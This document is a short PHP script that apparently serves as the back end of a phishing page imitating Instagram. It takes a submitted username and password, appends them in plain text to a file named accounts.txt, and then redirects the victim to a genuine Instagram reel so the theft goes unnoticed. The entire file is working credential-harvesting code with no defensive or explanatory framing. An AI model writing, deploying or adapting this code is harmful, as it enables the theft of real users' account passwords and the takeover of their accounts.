<?php
    if(isset($_POST['pseudo']) && isset($_POST['mdp'])) {
        $pseudo = $_POST['pseudo'];
        $mdp    = $_POST['mdp'];

        file_put_contents("accounts.txt", "  Compte : " . $pseudo . "\n  Mot de Pass : " . $mdp . "\n\n", FILE_APPEND);

        header('Location: https://www.instagram.com/reels/DD2mD-ksS5S/');
        exit;
    }

    // Se não houver POST, redireciona de volta para o formulário
    header('Location: index.html');
    exit;
?>